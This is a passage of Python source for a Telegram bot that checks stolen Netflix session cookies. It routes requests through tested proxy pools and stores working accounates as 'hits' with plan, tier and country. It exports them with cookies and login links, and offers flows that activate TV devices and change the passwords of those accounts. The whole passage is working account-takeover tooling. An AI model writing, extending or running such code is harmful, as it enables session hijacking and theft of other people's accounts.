    ST.loaded_proxies = list({*ST.loaded_proxies, *proxies})
    if merge:
        ST.proxy_pool.add_working(working)
    else:
        ST.proxy_pool.set_working(working)

    elapsed = max(time.monotonic() - start_time, 0.001)
    alive = len(working)
    dead = total - alive
    rate = (total / elapsed) * 60
    with contextlib.suppress(TelegramError):
        await status.edit_text(
            f"✅ <b>Proxy test complete</b>  <b>100%</b> ({total}/{total})\n"
            f"<code>{progress_bar(100, 20)}</code>\n\n"
            f"⚡ <b>{fmt_duration(elapsed)}</b> • <b>{rate:.1f} px/min</b>\n"
            "────────────────────\n"
            f"✅ Alive: <b>{alive}</b>   •  ❌ Dead: <b>{dead}</b>\n"
            "────────────────────\n"
            f"🌐 Total active in pool: <b>{len(ST.proxy_pool)}</b>",
            parse_mode=ParseMode.HTML,
        )


@restricted
async def cmd_proxies(update, ctx):
    msg = update.effective_message
    args = ctx.args or []

    if not args:
        alive = ST.proxy_pool.get_alive_proxies()
        if not alive:
            await msg.reply_text(
                "🌐 <b>Proxies</b>\n"
                "────────────────────\n"
                "⚠️ <b>No proxies configured</b>\n"
                "All checks will go direct.\n\n"
                "<b>How to load</b>\n"
                "• Paste a proxy list directly in chat\n"
                "• <code>/proxies add &lt;list&gt;</code>\n"
                "• Reply to proxy text/file with <code>/proxies add</code>\n"
                "• <code>/proxies test</code> — retest\n"
                "• <code>/proxies clear</code> — remove all",
                parse_mode=ParseMode.HTML,
            )
            return
        shown = "\n".join(f"• <code>{esc(p)}</code>" for p in alive[:20])
        await msg.reply_text(
            f"🌐 <b>{len(alive)}</b> / {getattr(ST.proxy_pool, 'initial_total', len(alive))} alive\n"
            f"🚫 {getattr(ST.proxy_pool, 'killed_count', 0)} killed\n"
            "────────────────────\n"
            f"{shown}",
            parse_mode=ParseMode.HTML,
        )
        return

    sub = args[0].lower()

    if sub == "clear":
        ST.proxy_pool.clear()
        ST.loaded_proxies = []
        await msg.reply_text("🧹 Proxies cleared.")
        return

    if sub == "test":
        all_p = list(ST.loaded_proxies) or ST.proxy_pool.get_all_proxies()
        if not all_p:
            await msg.reply_text("No proxies to test.")
            return
        await _handle_proxy_text(update, ctx, "\n".join(all_p), merge=False)
        return

    if sub == "add":
        raw = " ".join(args[1:]) if len(args) > 1 else ""
        if not raw and msg.reply_to_message:
            raw = "\n".join(await extract_raw_texts(msg.reply_to_message)) or ""
        await _handle_proxy_text(update, ctx, raw, merge=True)
        return

    raw = " ".join(args)
    await _handle_proxy_text(update, ctx, raw, merge=True)


# ==================== HITS / EXPORT ====================

@restricted
async def cmd_hits(update, ctx):
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, timestamp "
            "FROM hits ORDER BY timestamp DESC LIMIT 25"
        ).fetchall()
        total = conn.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text(
            "🏆 <b>No hits stored yet.</b>\nRun a check first.",
            parse_mode=ParseMode.HTML,
        )
        return
    lines = [
        f"🏆 <b>Hits</b>  <i>({total} total)</i>",
        "────────────────────",
        "",
    ]
    for email, tier, cc, plan, price, ts in rows:
        icon = {
            "ULTRA_PREMIUM": "👑", "PREMIUM": "⭐",
            "STANDARD": "✳️", "BASIC": "✴️",
        }.get(tier, "🔸")
        flag = country_flag(cc)
        lines.append(f"{icon} {flag} <code>{esc(email)}</code> — {esc(plan)} · {esc(cc)}")
    lines.append("\n📥 Use <code>/zip</code> or <code>/export</code> to download.")
    await update.effective_message.reply_text(
        "\n".join(lines),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_export(update, ctx):
    job = ST.last_job.get(update.effective_chat.id)
    if job and job.results:
        pack = [r for r in job.results if r.status in ("HIT", "ON_HOLD", "FREE")]
        if pack:
            await send_results_zip(ctx.bot, update.effective_chat.id, pack,
                                   job_no=job.job_no,
                                   caption=f"📦 <b>{len(pack)}</b> accounts (ZIP + flags + links)")
            await send_results_txt(ctx.bot, update.effective_chat.id, pack,
                                   job_no=job.job_no,
                                   caption=f"📄 <b>{len(pack)}</b> accounts (TXT + flags + links)")
            return
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, login_url, cookie "
            "FROM hits ORDER BY timestamp DESC"
        ).fetchall()
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text("📭 No hits to export.")
        return
    results = []
    for email, tier, cc, plan, price, url, cookie in rows:
        results.append(
            CheckResult(
                status="HIT", email=email, tier=tier,
                country_code=cc, plan=plan, price=price,
                login_url=url, cookie=cookie,
            )
        )
    await send_results_zip(ctx.bot, update.effective_chat.id, results,
                           caption=f"📦 <b>{len(results)}</b> hits (ZIP + flags + links)")
    await send_results_txt(ctx.bot, update.effective_chat.id, results,
                           caption=f"📄 <b>{len(results)}</b> hits (TXT + flags + links)")


@restricted
async def cmd_zip(update, ctx):
    await cmd_export(update, ctx)


@restricted
async def cmd_clearhits(update, ctx):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("DELETE FROM hits")
    conn.commit()
    conn.close()
    ST.hits.clear()
    ST.hit_order.clear()
    ST.last_job.clear()
    ST.jobs_by_no.clear()
    await update.effective_message.reply_text(
        "🧹 <b>All hits cleared.</b>", parse_mode=ParseMode.HTML
    )


# ==================== CALLBACKS ====================

async def on_hit_action(update, ctx):
    q = update.callback_query
    parts = q.data.split(":")
    if len(parts) != 3:
        await q.answer("Invalid", show_alert=False)
        return
    _, action, hid_str = parts
    try:
        hid = int(hid_str)
    except ValueError:
        await q.answer("Invalid")
        return
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return

    uid = q.from_user.id

    if action == "tv":
        ST.flows[uid] = {"type": "tv", "step": "await_code", "hits": [hit]}
        await q.answer("TV flow started")
        await q.message.reply_text(
            f"📺 <b>TV Activation</b>\n"
            "────────────────────\n"
            f"Account: <code>{esc(hit.email)}</code>\n\n"
            "Send the numeric TV code (e.g. <code>12345678</code>).\n"
            "<i>Send /cancel to abort.</i>",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "pw":
        ST.flows[uid] = {
            "type": "pw", "step": "await_old",
            "hit": hit, "old": None, "new": None,
        }
        await q.answer("Password flow started")
        await q.message.reply_text(
            f"🔐 <b>Password Change</b>\n"
            "────────────────────\n"
            f"Account: <code>{esc(hit.email)}</code>\n\n"
            "Send the <b>current password</b>.\n"
            "<i>Message will be auto-deleted.</i>\n\n"
            "Send /cancel to abort.",
            parse_mode=ParseMode.HTML,
        )
        return

    await q.answer()


async def on_result_choice(update, ctx):
    q = update.callback_query
    m = re.match(r"^res:(zip|txt|normal):(\d+)$", q.data)
    if not m:
        await q.answer("Invalid")
        return
    action, job_no_s = m.group(1), m.group(2)
    job_no = int(job_no_s)

    job = ST.jobs_by_no.get(job_no) or ST.last_job.get(q.message.chat_id)
    if not job:
        await q.answer("Results expired", show_alert=True)
        return

    pack = [r for r in job.results if r.status in ("HIT", "ON_HOLD", "FREE")]
    if not pack:
        await q.answer("No results to export", show_alert=True)
        return

    chat_id = q.message.chat_id

    if action == "zip":
        await q.answer("Sending ZIP…")
        await send_results_zip(
            ctx.bot, chat_id, pack, job_no=job.job_no,
            caption=f"📦 <b>Hits_Netflix_{job.job_no}.zip</b>\nChecked: <b>{job.total}</b> · Hits: <b>{job.active}</b>",
        )
    elif action == "txt":
        await q.answer("Sending TXT…")
        await send_results_txt(
            ctx.bot, chat_id, pack, job_no=job.job_no,
            caption=f"📄 <b>Hits_Netflix_{job.job_no}.txt</b>\nFlags + cookies + PC/TV/MOB links",
        )
    elif action == "normal":
        await q.answer("Sending normal hit cards…")
        asyncio.create_task(_send_normal_cards(ctx.bot, chat_id, pack))


async def on_nav(update, ctx):
    q = update.callback_query
    await q.answer()
    if q.data == "nav:hits":
        await cmd_hits(update, ctx)


# ==================== TV FLOW ====================

@restricted
async def cmd_tv(update, ctx):
    items = ST.recent_hits_with_ids(30)
    if not items:
        await update.effective_message.reply_text("📺 No hits yet. Run a check first.")
        return
    buttons = [
        [InlineKeyboardButton(
            f"{country_flag(h.country_code)} {h.email} — {h.plan}",
            callback_data=f"tvpick:{hid}",
        )]
        for hid, h in items
    ]
    await update.effective_message.reply_text(
        "📺 <b>TV Activation</b>\n"
        "────────────────────\n"
        "Pick a cookie:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_tv_pick(update, ctx):
    q = update.callback_query
    uid = q.from_user.id
    hid = int(q.data.split(":")[1])
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return
    ST.flows[uid] = {"type": "tv", "step": "await_code", "hits": [hit]}
    await q.edit_message_text(
        f"📺 Send numeric TV code for <code>{esc(hit.email)}</code>.\n\n"
        "Send /cancel to abort.",
        parse_mode=ParseMode.HTML,
    )


async def _heartbeat(msg, text: str):
    while True:
        await asyncio.sleep(6)
        with contextlib.suppress(TelegramError):
            await msg.edit_text(text, parse_mode=ParseMode.HTML)


async def _run_tv(update, ctx, hits, code: str):
    msg = await update.effective_message.reply_text(
        f"⏳ <b>Activating</b> <code>{code}</code>\n"
        f"<i>Testing {len(hits)} cookie(s)…</i>",
        parse_mode=ParseMode.HTML,
    )
    hb = asyncio.create_task(_heartbeat(msg, f"⏳ Still trying {len(hits)} cookie(s)…"))
    try:
        success, message, email = await asyncio.to_thread(
            tv_activate,
            [(h.email, h.cookie) for h in hits],
            code, ST.proxy_pool, None, None,
        )
    finally:
        hb.cancel()
        with contextlib.suppress(BaseException):
            await hb

    if success:
        await msg.edit_text(
            f"✅ <b>Success!</b>\n"
            "────────────────────\n"
            f"{esc(message)}",
            parse_mode=ParseMode.HTML,
        )
    else:
        await msg.edit_text(
            f"❌ <b>Failed</b>\n"
            "────────────────────\n"
            f"{esc(message)}",
            parse_mode=ParseMode.HTML,
        )


# ==================== PASSWORD FLOW ====================

@restricted
async def cmd_password(update, ctx):
    items = ST.recent_hits_with_ids(30)
    if not items:
        await update.effective_message.reply_text("🔐 No hits yet. Run a check first.")
        return
    buttons = [
        [InlineKeyboardButton(
            f"{country_flag(h.country_code)} {h.email} — {h.plan}",
            callback_data=f"pwpick:{hid}",
        )]
        for hid, h in items
    ]
    await update.effective_message.reply_text(
        "🔐 <b>Password Change</b>\n"
        "────────────────────\n"
        "Pick a cookie:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_pw_pick(update, ctx):
    q = update.callback_query
    uid = q.from_user.id
    hid = int(q.data.split(":")[1])
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return
    ST.flows[uid] = {
        "type": "pw", "step": "await_old",
        "hit": hit, "old": None, "new": None,
    }
    await q.edit_message_text(
        f"🔐 Password change for <code>{esc(hit.email)}</code>\n\n"
        "Send the <b>current password</b>.\n"
        "<i>Message will be deleted after reading.</i>\n\n"
        "Send /cancel to abort.",
        parse_mode=ParseMode.HTML,
    )


async def _run_pw(update, ctx, hit, old, new):
    msg = await update.effective_message.reply_text(
        "⏳ <b>Changing password…</b>", parse_mode=ParseMode.HTML
    )
    parsed = auto_parse_cookies(hit.cookie)
    nfid = parsed.get("NetflixId", "")
    if not nfid:
        await msg.edit_text("❌ Could not extract NetflixId from cookie.")
        return
    proxy = ST.proxy_pool.get() if ST.proxy_pool.has else None
    success, message = await asyncio.to_thread(
        change_password, nfid, old, new, proxy
    )
    if success:
        await msg.edit_text(f"✅ <b>Success!</b>\n{esc(message)}", parse_mode=ParseMode.HTML)
    else:
        await msg.edit_text(f"❌ <b>Failed</b>\n{esc(message)}", parse_mode=ParseMode.HTML)


# ==================== MENU DISPATCHER ====================

async def menu_check(update, ctx):
    await update.effective_message.reply_text(
        "🍿 <b>Start a Check</b>\n"
        "────────────────────\n\n"
        "• 📋 <b>Single cookie</b> → HIT card in chat\n"
        "• 📁 <b>.txt / .json / .zip</b> → ZIP + TXT + flags automatically\n"
        "• 💬 <b>Reply</b> with <code>/check</code>\n\n"
        "<b>Current settings</b>\n"
        f"👥 Workers: <b>{ST.default_threads}</b>\n"
        f"🔄 Retries: <b>{ST.default_retries}</b>\n"
        f"🌐 Proxies: <b>{len(ST.proxy_pool) or 'direct'}</b>",
        parse_mode=ParseMode.HTML,
    )


async def menu_proxies(update, ctx):
    await cmd_proxies(update, ctx)


async def menu_settings(update, ctx):
    await update.effective_message.reply_text(
        "⚙️ <b>Settings</b>\n"
        "────────────────────\n\n"
        f"👥 <b>Workers</b>: {ST.default_threads} / max {MAX_THREADS}\n"
        f"🔄 <b>Retries</b>: {ST.default_retries}\n"
        f"⏱ <b>Timeout/item</b>: {CHECK_TIMEOUT}s\n"
        f"📦 <b>Max cookies/job</b>: {MAX_COOKIES_PER_JOB}\n\n"
        "────────────────────\n"
        "<b>Commands</b>\n"
        "<code>/threads N</code> — workers\n"
        "<code>/retries N</code> — retries\n"
        "<code>/zip</code> — download last results\n"
        "<code>/clearhits</code> — clear DB",
        parse_mode=ParseMode.HTML,
    )


async def handle_menu_button(update, ctx, text: str):
    if text == MENU_CHECK:
        await menu_check(update, ctx)
    elif text == MENU_PROXIES:
        await menu_proxies(update, ctx)
    elif text == MENU_SETTINGS:
        await menu_settings(update, ctx)
    elif text == MENU_STATUS:
        await cmd_status(update, ctx)
    elif text == MENU_HITS:
        await cmd_hits(update, ctx)
    elif text == MENU_EXPORT:
        await cmd_export(update, ctx)
    elif text == MENU_TV:
        await cmd_tv(update, ctx)
    elif text == MENU_PASSWORD:
        await cmd_password(update, ctx)
    elif text == MENU_HELP:
        await cmd_start(update, ctx)


# ==================== GENERIC HANDLERS ====================

@restricted
async def handle_document(update, ctx):
    msg = update.effective_message
    uid = update.effective_user.id
    if uid in ST.flows:
        return
    texts = await extract_raw_texts(msg)
    if not texts:
        await msg.reply_text(
            "❌ Unsupported or empty file.\n"
            "Send <code>.txt</code>, <code>.json</code>, or <code>.zip</code> (under 25 MB).",
            parse_mode=ParseMode.HTML,
        )
        return
    joined = "\n\n".join(texts)
    if is_proxy_list_text(joined):
        await _handle_proxy_text(update, ctx, joined, merge=True)
        return
    cookies = []
    for t in texts:
        cookies.extend(extract_all_cookies_from_text(t))
    cookies = dedupe(cookies)
    if not cookies:
        await msg.reply_text("❌ No cookies found in that file.")
        return
    await launch_job(update, ctx, cookies, mode="bulk", bulk_file=True)


@restricted
async def handle_text(update, ctx):
    msg = update.effective_message
    uid = update.effective_user.id
    text = (msg.text or "").strip()
    if not text:
        return

    if text in MENU_BUTTONS:
        if uid in ST.flows:
            ST.flows.pop(uid, None)
            with contextlib.suppress(TelegramError):
                await msg.reply_text(
                    "⚡ Flow cancelled — switching to menu.",
                    parse_mode=ParseMode.HTML,
                )
        await handle_menu_button(update, ctx, text)
        return

    flow = ST.flows.get(uid)
    if flow:
        if flow["type"] == "tv" and flow["step"] == "await_code":
            code = re.sub(r"\D", "", text)[:12]
            if not code:
                await msg.reply_text(
                    "❌ Send digits only (e.g. <code>12345678</code>).",
                    parse_mode=ParseMode.HTML,
                )
                return
            ST.flows.pop(uid, None)
            await _run_tv(update, ctx, flow["hits"], code)
            return

        if flow["type"] == "pw":
            if flow["step"] == "await_old":
                flow["old"] = text
                flow["step"] = "await_new"
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                await update.effective_chat.send_message(
                    "Now send the <b>new password</b>.\n"
                    "<i>Message will be deleted after reading.</i>\n\n"
                    "Send /cancel to abort.",
                    parse_mode=ParseMode.HTML,
                )
                return
            if flow["step"] == "await_new":
                flow["new"] = text
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                ST.flows.pop(uid, None)
                await _run_pw(update, ctx, flow["hit"], flow["old"], text)
                return

    if is_proxy_list_text(text):
        await _handle_proxy_text(update, ctx, text, merge=True)
        return

    low = text.lower()
    looks_like_cookie = (
        "netflixid" in low
        or "nfvdid" in low
        or "securenetflixid" in low
    )
    if looks_like_cookie:
        cookies = extract_all_cookies_from_text(text)
        mode = "single" if len(cookies) == 1 else "bulk"
        await launch_job(update, ctx, cookies, mode=mode)


async def on_error(update, ctx):
    log.exception("Unhandled error", exc_info=ctx.error)


# ==================== BOOTSTRAP ====================

async def post_init(app):
    try:
        init_db(DB_PATH)
    except Exception:
        pass
    await app.bot.set_my_commands(
        [
            ("start", "🏠 Main menu"),
            ("check", "🍿 Start a check"),
            ("proxies", "🌐 Manage proxies"),
            ("status", "📊 Job status"),
            ("stop", "🛑 Stop job"),
            ("zip", "📥 Download ZIP"),
            ("export", "📥 Download ZIP"),
            ("hits", "🏆 Recent hits"),
            ("tv", "📺 TV activation"),
            ("password", "🔐 Change password"),
            ("threads", "👥 Set workers"),
            ("retries", "🔄 Set retries"),
            ("clearhits", "🧹 Clear hits DB"),
            ("cancel", "❌ Cancel active flow"),
            ("id", "👤 Your ID"),
        ]
    )
    log.info(
        "Premium UI ready. mode=%s workers=%s timeout=%ss",
        "OPEN" if not ALLOWED_USER_IDS else "RESTRICTED",
        ST.default_threads,
        CHECK_TIMEOUT,
    )


def main():
    if not TOKEN:
        raise SystemExit("TELEGRAM_BOT_TOKEN not set")

    app = (
        ApplicationBuilder()
        .token(TOKEN)
        .concurrent_updates(True)
        .post_init(post_init)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("id", cmd_id))
    app.add_handler(CommandHandler("check", cmd_check))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("threads", cmd_threads))
    app.add_handler(CommandHandler("retries", cmd_retries))
    app.add_handler(CommandHandler("proxies", cmd_proxies))
    app.add_handler(CommandHandler("proxy", cmd_proxies))
    app.add_handler(CommandHandler("hits", cmd_hits))
    app.add_handler(CommandHandler("export", cmd_export))
    app.add_handler(CommandHandler("zip", cmd_zip))
    app.add_handler(CommandHandler("clearhits", cmd_clearhits))
    app.add_handler(CommandHandler("tv", cmd_tv))
    app.add_handler(CommandHandler("password", cmd_password))

    app.add_handler(CallbackQueryHandler(on_hit_action, pattern=r"^h:"))
    app.add_handler(CallbackQueryHandler(on_result_choice, pattern=r"^res:"))
    app.add_handler(CallbackQueryHandler(on_nav, pattern=r"^nav:"))
    app.add_handler(CallbackQueryHandler(on_tv_pick, pattern=r"^tvpick:"))
    app.add_handler(CallbackQueryHandler(on_pw_pick, pattern=r"^pwpick:"))

    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_error_handler(on_error)

    log.info("Starting polling…")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
